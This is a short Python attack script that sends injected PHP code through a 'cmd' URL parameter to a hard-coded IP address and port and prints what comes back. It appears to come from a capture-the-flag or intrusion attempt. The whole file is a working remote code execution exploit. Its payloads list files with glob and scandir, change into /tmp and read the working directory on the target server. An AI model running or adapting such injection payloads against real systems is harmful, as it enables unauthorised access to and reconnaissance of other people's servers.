import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v, label=""):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        r=urllib.request.urlopen(url, timeout=25); b=r.read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    print(f"[{label}] sent={v!r}")
    print("   OUT> " + b.split(b"?>")[-1][:500].decode('utf-8','replace').replace("\n"," | ")[:500])

run("print(implode(',',glob('*')))?>x", "cwd listing via glob")
run("chdir('/tmp')?>x", "chdir /tmp")
run("print(implode(',',glob('/tmp/*')))?>x", "glob /tmp/*")
run("print(getcwd())?>x", "getcwd")
run("print(scandir('.')[1])?>x", "scandir .")
